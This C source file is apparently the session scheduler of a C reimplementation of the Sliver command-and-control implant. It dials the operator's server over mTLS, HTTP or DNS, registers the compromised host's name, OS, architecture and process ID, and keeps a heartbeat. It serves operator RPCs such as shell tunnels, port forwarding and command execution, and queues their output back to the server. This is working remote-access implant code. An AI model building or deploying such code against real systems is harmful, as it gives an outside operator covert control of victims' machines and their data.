/* src/modes/session.c - interactive session scheduler.
 *
 * Owns the session lifecycle only: register, accept-driven request/response and
 * teardown. The wire pipeline (TLS, MUX/1, yamux, signed frames) lives behind
 * sliver/channel.h so a second scheduler (beacon) and additional transports can
 * reuse it unchanged.
 */
#include "sliver/session.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "sliver/channel.h"
#include "sliver/config.h"
#include "sliver/log.h"
#include "sliver/platform.h"
#include "sliver/proto.h"
#include "sliver/rpc.h"

#define SLIVER_HEARTBEAT_INTERVAL_MS 120000u
#define SLIVER_HEARTBEAT_TICK_MS 200u
/* Bounds for a configured heartbeat: below 5 s the ping traffic becomes noise on
 * a long-poll channel, above an hour the server drops the session long before the
 * next ping. */
#define SLIVER_HEARTBEAT_MIN_MS 5000u
#define SLIVER_HEARTBEAT_MAX_MS 3600000u

/* Ping cadence: the injected configuration may override it (heartbeat_interval_ns),
 * otherwise the compile-time default applies. */
static uint32_t heartbeat_interval_ms(void) {
  long long ns = sliver_config_heartbeat_interval_ns();
  long long ms = ns > 0 ? ns / 1000000LL : (long long)SLIVER_HEARTBEAT_INTERVAL_MS;
  if (ms < (long long)SLIVER_HEARTBEAT_MIN_MS) {
    return SLIVER_HEARTBEAT_MIN_MS;
  }
  if (ms > (long long)SLIVER_HEARTBEAT_MAX_MS) {
    return SLIVER_HEARTBEAT_MAX_MS;
  }
  return (uint32_t)ms;
}

typedef struct {
  sliver_channel_t *ch;
  sliver_mutex_t *tx_lock;
  volatile int stop;
  volatile int closed;
} session_tx_t;

/* Sends one already-built envelope through the channel. Serialised per session
 * and refuses to touch the channel once teardown started. */
static int send_envelope(session_tx_t *tx, const void *envelope, size_t len) {
  int rc;

  if (tx->tx_lock != NULL) {
    sliver_mutex_lock(tx->tx_lock);
  }
  if (tx->closed || tx->ch == NULL) {
    if (tx->tx_lock != NULL) {
      sliver_mutex_unlock(tx->tx_lock);
    }
    return -1;
  }
  /* Last line of defence: DNS cannot carry more than ~48 KiB in one envelope, and
   * chunking a megabyte would run for minutes before the server gives up. Refuse
   * here so every sender (session replies, the exec worker, shell tunnels) hits the
   * same wall with a log line instead of a silent RPC timeout. */
  if (tx->ch->max_envelope != 0 && len > tx->ch->max_envelope) {
    LOG_WARN("session: refusing to send %u bytes on this transport (limit %u)",
             (unsigned)len, (unsigned)tx->ch->max_envelope);
    if (tx->tx_lock != NULL) {
      sliver_mutex_unlock(tx->tx_lock);
    }
    return -1;
  }
  rc = tx->ch->send(tx->ch, envelope, len);
  if (tx->tx_lock != NULL) {
    sliver_mutex_unlock(tx->tx_lock);
  }
  return rc;
}

/* Envelope{ID, UnknownMessageType = true}. */
static int encode_unknown_reply(sliver_buf_t *out, int64_t id) {
  sliver_buf_init(out);
  if (sliver_buf_put_int64(out, 1, id) != 0) {
    return -1;
  }
  return sliver_buf_put_bool(out, 4, 1);
}

/* Lets the shell and portfwd modules push frames through the same sender. */
static session_tx_t *g_tx = NULL;

/* --- outbound queue for worker threads ---------------------------------- */
/* POLL transports (DNS, HTTP) are not thread-safe: the async exec worker and the
 * shell reader used to call the channel directly while the session loop was inside a
 * poll, which corrupted the DNS message counter and made the server drop the reply
 * (the implant logged "response send -> 0" while the operator saw nothing at all).
 * Worker sends are queued here and drained by the session loop, so the channel only
 * ever has one user. */
#define SESSION_OUT_QUEUE 32

typedef struct {
  sliver_buf_t env;
  int generation; /* which dial this was queued on (see g_chan_generation) */
} session_out_t;

static session_out_t g_out_queue[SESSION_OUT_QUEUE];
static int g_out_count = 0;
static sliver_mutex_t *g_out_lock = NULL;
/* Incremented on every successful dial: an envelope queued on generation N only
 * makes sense on that connection, because the server correlates replies with the
 * RPC on the session it was issued on. */
static int g_chan_generation = 0;

int sliver_session_generation(void) {
  return g_chan_generation;
}

static int session_out_enqueue(sliver_buf_t *env) {
  int rc = -1;

  if (g_out_lock == NULL) {
    g_out_lock = sliver_mutex_create();
  }
  if (g_out_lock != NULL) {
    sliver_mutex_lock(g_out_lock);
  }
  if (g_out_count < SESSION_OUT_QUEUE) {
    g_out_queue[g_out_count].env = *env;
    g_out_queue[g_out_count].generation = g_chan_generation;
    g_out_count++;
    sliver_buf_init(env); /* the queue owns the buffer now */
    rc = 0;
  }
  if (g_out_lock != NULL) {
    sliver_mutex_unlock(g_out_lock);
  }
  if (rc != 0) {
    LOG_WARN("session: outbound queue full, dropping a %u byte message", (unsigned)env->len);
  }
  return rc;
}

/* Drains the queue on the loop thread (the only thread allowed to touch `tx`). */
static void session_out_flush(session_tx_t *tx) {
  for (;;) {
    sliver_buf_t env;
    int have;
    int gen = 0;

    sliver_buf_init(&env);
    if (g_out_lock != NULL) {
      sliver_mutex_lock(g_out_lock);
    }
    have = g_out_count > 0;
    if (have) {
      env = g_out_queue[0].env;
      gen = g_out_queue[0].generation;
      if (g_out_count > 1) {
        memmove(&g_out_queue[0], &g_out_queue[1],
                (size_t)(g_out_count - 1) * sizeof(g_out_queue[0]));
      }
      g_out_count--;
    }
    if (g_out_lock != NULL) {
      sliver_mutex_unlock(g_out_lock);
    }
    if (!have) {
      return;
    }
    if (gen != g_chan_generation) {
      /* The connection this reply belongs to is gone; sending it on the new one
       * would reference an RPC the server has already dropped. */
      LOG_WARN("session: dropping %u byte reply queued on generation %d (now %d)",
               (unsigned)env.len, gen, g_chan_generation);
      sliver_buf_free(&env);
      continue;
    }
    if (send_envelope(tx, env.data, env.len) != 0) {
      LOG_WARN("session: queued send failed (%u bytes)", (unsigned)env.len);
    } else {
      LOG_DEBUG("session: queued send ok (%u bytes, generation %d)", (unsigned)env.len, gen);
    }
    sliver_buf_free(&env);
  }
}
static int rpc_send_adapter(int64_t envelope_id, uint32_t type, const void *data, size_t len) {
  sliver_buf_t env;
  int rc;

  if (g_tx == NULL) {
    return -1;
  }
  sliver_buf_init(&env);
  if (sliver_envelope_encode(&env, envelope_id, type, data, len) != 0) {
    sliver_buf_free(&env);
    return -1;
  }
  rc = session_out_enqueue(&env);
  sliver_buf_free(&env);
  return rc;
}

static int shell_send_adapter(uint32_t type, const void *data, size_t len) {
  sliver_buf_t env;
  int rc;

  if (g_tx == NULL) {
    return -1;
  }
  sliver_buf_init(&env);
  if (sliver_envelope_encode(&env, 0, type, data, len) != 0) {
    sliver_buf_free(&env);
    return -1;
  }
  rc = session_out_enqueue(&env);
  sliver_buf_free(&env);
  return rc;
}

/* Heartbeat: keeps NAT bindings alive and lets the server notice a dead peer. */
static void heartbeat_thread(void *arg) {
  session_tx_t *tx = (session_tx_t *)arg;
  uint32_t waited = 0;
  const uint32_t interval_ms = heartbeat_interval_ms();
  LOG_INFO("session: heartbeat every %u ms", (unsigned)interval_ms);

  while (!tx->stop) {
    sliver_sleep_ms(SLIVER_HEARTBEAT_TICK_MS);
    if (tx->stop) {
      break;
    }
    waited += SLIVER_HEARTBEAT_TICK_MS;
    if (waited < interval_ms) {
      continue;
    }
    waited = 0;
    {
      sliver_buf_t ping;
      sliver_buf_t env;
      sliver_buf_init(&ping);
      sliver_buf_init(&env);
      if (sliver_ping_encode(&ping, 31337) == 0 &&
          sliver_envelope_encode(&env, 0, SLIVER_MSG_PING, ping.data, ping.len) == 0) {
        /* Queued, not sent: this runs on its own thread and POLL channels are not
         * thread-safe (a concurrent send lost the message outright). */
        if (session_out_enqueue(&env) != 0) {
          LOG_WARN("session: heartbeat could not be queued");
        }
        sliver_buf_free(&env);
        LOG_DEBUG("session: heartbeat ping sent");
      }
      sliver_buf_free(&ping);
    }
  }
}

/* Encodes and sends one reply for `envelope`; returns 0 on success. */
static int session_send_result(session_tx_t *tx, const sliver_envelope_t *envelope,
                               const sliver_rpc_result_t *result) {
  sliver_buf_t reply;
  int rc;
  sliver_buf_init(&reply);
  /* A transport with a hard per-message budget (DNS) cannot ship a large reply;
   * answer with an explicit error instead of letting the server sit on an RPC
   * timeout while the operator wonders what happened. */
  if (tx->ch != NULL && tx->ch->max_envelope != 0 &&
      result->message.len > tx->ch->max_envelope) {
    char msg[160];
    (void)snprintf(msg, sizeof(msg),
                   "reply too large for this transport (%u bytes, limit %u); shrink the "
                   "command output (e.g. redirect it to a file and download)",
                   (unsigned)result->message.len, (unsigned)tx->ch->max_envelope);
    LOG_WARN("session: %s", msg);
    return sliver_empty_response_encode(&reply, msg) == 0 &&
                   send_envelope(tx, reply.data, reply.len) == 0
               ? 0
               : -1;
  }
  if (sliver_envelope_encode(&reply, envelope->id, result->resp_type, result->message.data,
                             result->message.len) != 0 ||
      send_envelope(tx, reply.data, reply.len) != 0) {
    LOG_WARN("session: response send failed for type %u", envelope->type);
    rc = -1;
  } else {
    LOG_DEBUG("session: handled type %u -> %u (%u bytes)", envelope->type, result->resp_type,
              (unsigned)result->message.len);
    rc = 0;
  }
  sliver_buf_free(&reply);
  return rc;
}

/* Dispatches one envelope and answers it: handled -> typed reply, explicitly
 * silent -> nothing, unknown -> UnknownMessageType. */
static void session_serve_envelope(session_tx_t *tx, const sliver_envelope_t *envelope) {
  sliver_rpc_result_t result = {0};
  sliver_rpc_dispatch(envelope, &result);
  if (result.no_response) {
    sliver_rpc_result_free(&result);
    return;
  }
  if (result.handled) {
    (void)session_send_result(tx, envelope, &result);
    sliver_rpc_result_free(&result);
    return;
  }
  {
    sliver_buf_t reply;
    LOG_INFO("session: unsupported message type %u, sending UnknownMessageType", envelope->type);
    if (encode_unknown_reply(&reply, envelope->id) == 0) {
      if (send_envelope(tx, reply.data, reply.len) != 0) {
        LOG_ERROR("session: unknown-type reply send failed");
      } else {
        LOG_DEBUG("session: unknown-type reply sent (%u bytes)", (unsigned)reply.len);
      }
      sliver_buf_free(&reply);
    }
  }
}
int sliver_session_run(const sliver_session_config_t *cfg) {
  sliver_channel_t *ch = NULL;
  sliver_buf_t reg_buf, env_buf;
  sliver_register_t reg;
  /* Static: detached workers may hold a stale &tx past this function's return,
   * so the sender object must outlive the session frame (see teardown). */
  static session_tx_t tx;
  static sliver_mutex_t *tx_lock = NULL;
  sliver_thread_t *heartbeat = NULL;
  char err[256];
  int rc = -1;

  /* Only the signing material is universal: an http(s):// build carries no mTLS
   * certificates, so requiring them here silently aborted every HTTP session. */
  if (cfg == NULL || cfg->host == NULL || cfg->age_private_key == NULL ||
      cfg->server_minisign_pubkey == NULL) {
    LOG_ERROR("session: incomplete configuration (host/signing material missing)");
    return -1;
  }
  if (cfg->url != NULL && strncmp(cfg->url, "mtls://", 7) == 0 &&
      (cfg->ca_pem == NULL || cfg->cert_pem == NULL || cfg->key_pem == NULL)) {
    LOG_ERROR("session: mTLS material missing for mtls:// endpoint");
    return -1;
  }

  sliver_buf_init(&reg_buf);
  sliver_buf_init(&env_buf);

  err[0] = '\0';
  if (sliver_channel_dial(cfg->url, cfg->host, cfg->port, cfg->ca_pem, cfg->cert_pem, cfg->key_pem,
                          cfg->age_private_key, cfg->server_minisign_pubkey, &ch, err,
                          sizeof(err)) != 0) {
    LOG_ERROR("session: %s", err);
    return -1;
  }
  LOG_INFO("session: handshake ok (%s)", ch->describe(ch));
  sliver_rpc_set_reply_limit(ch->max_envelope);
  g_chan_generation++;
  LOG_DEBUG("session: channel generation %d", g_chan_generation);

  if (tx_lock == NULL) {
    tx_lock = sliver_mutex_create();
  }
  tx.ch = ch;
  tx.tx_lock = tx_lock;
  tx.stop = 0;
  tx.closed = 0;
  g_tx = &tx;
  sliver_shell_set_sender(shell_send_adapter);
  sliver_portfwd_set_sender(shell_send_adapter);
  sliver_rpc_set_sender(rpc_send_adapter);
  /* A session has a live duplex link, so shell/tunnels/port forwarding work. */
  sliver_rpc_set_capabilities(SLIVER_CAP_TUNNEL);

  /* Register: Envelope{Type = MsgRegister, Data = Register}. */
  reg = cfg->reg;
  (void)snprintf(reg.active_c2, sizeof(reg.active_c2), "mtls://%s:%u", cfg->host,
                 (unsigned)cfg->port);
  if (sliver_register_encode(&reg_buf, &reg) != 0 ||
      sliver_envelope_encode(&env_buf, 0, SLIVER_MSG_REGISTER, reg_buf.data,
                             reg_buf.len) != 0) {
    LOG_ERROR("session: cannot encode register");
    goto out;
  }
  if (send_envelope(&tx, env_buf.data, env_buf.len) != 0) {
    LOG_ERROR("session: register send failed");
    goto out;
  }
  sliver_buf_free(&env_buf);
  sliver_buf_init(&env_buf);
  LOG_INFO("session: registered as %s (%s/%s, pid %d)", reg.name, reg.os, reg.arch,
           reg.pid);

  heartbeat = sliver_thread_create(heartbeat_thread, &tx);

  /* Serve server initiated streams until the connection dies. */
  for (;;) {
    sliver_envelope_t envelope;
    int r;

    /* Flush anything the worker threads queued (exec results, shell output, pings):
     * the channel only ever has this thread as a user. */
    session_out_flush(&tx);
    r = ch->recv(ch, &env_buf);
    if (r == 1) {
      /* Not a clean end: the caller must reconnect (the Go implant retries). */
      LOG_INFO("session: connection closed");
      rc = -1;
      break;
    }
    if (r < 0) {
      sliver_buf_free(&env_buf);
      sliver_buf_init(&env_buf);
      continue;
    }
    if (sliver_envelope_decode(env_buf.data, env_buf.len, &envelope) != 0) {
      LOG_WARN("session: bad envelope");
      sliver_buf_free(&env_buf);
      sliver_buf_init(&env_buf);
      continue;
    }

    /* Ping used to be special-cased here (log only, no reply), which made the
     * server's liveness probe time out; it goes through the dispatcher now. */
    session_serve_envelope(&tx, &envelope);
    sliver_buf_free(&env_buf);
    sliver_buf_init(&env_buf);
  }

out:
  tx.stop = 1;
  sliver_shell_shutdown();
  sliver_portfwd_shutdown();
  /* Mark the sender closed under the lock so any in-flight send_envelope
   * finishes first, then drop the channel reference it would otherwise touch
   * after the channel is freed below. */
  if (tx.tx_lock != NULL) {
    sliver_mutex_lock(tx.tx_lock);
    tx.closed = 1;
    tx.ch = NULL;
    g_tx = NULL;
    sliver_mutex_unlock(tx.tx_lock);
  } else {
    g_tx = NULL;
  }
  if (heartbeat != NULL) {
    (void)sliver_thread_join(heartbeat);
    heartbeat = NULL;
  }
  /* Do NOT destroy tx_lock here: detached workers (shell reader, portfwd relay,
   * execute/file workers) may still be in send_envelope() holding a reference to
   * the session tx/tx_lock. One leaked mutex per process is the safe trade. */
  sliver_buf_free(&reg_buf);
  sliver_buf_free(&env_buf);
  if (ch != NULL) {
    sliver_channel_free(ch);
  }
  return rc;
}
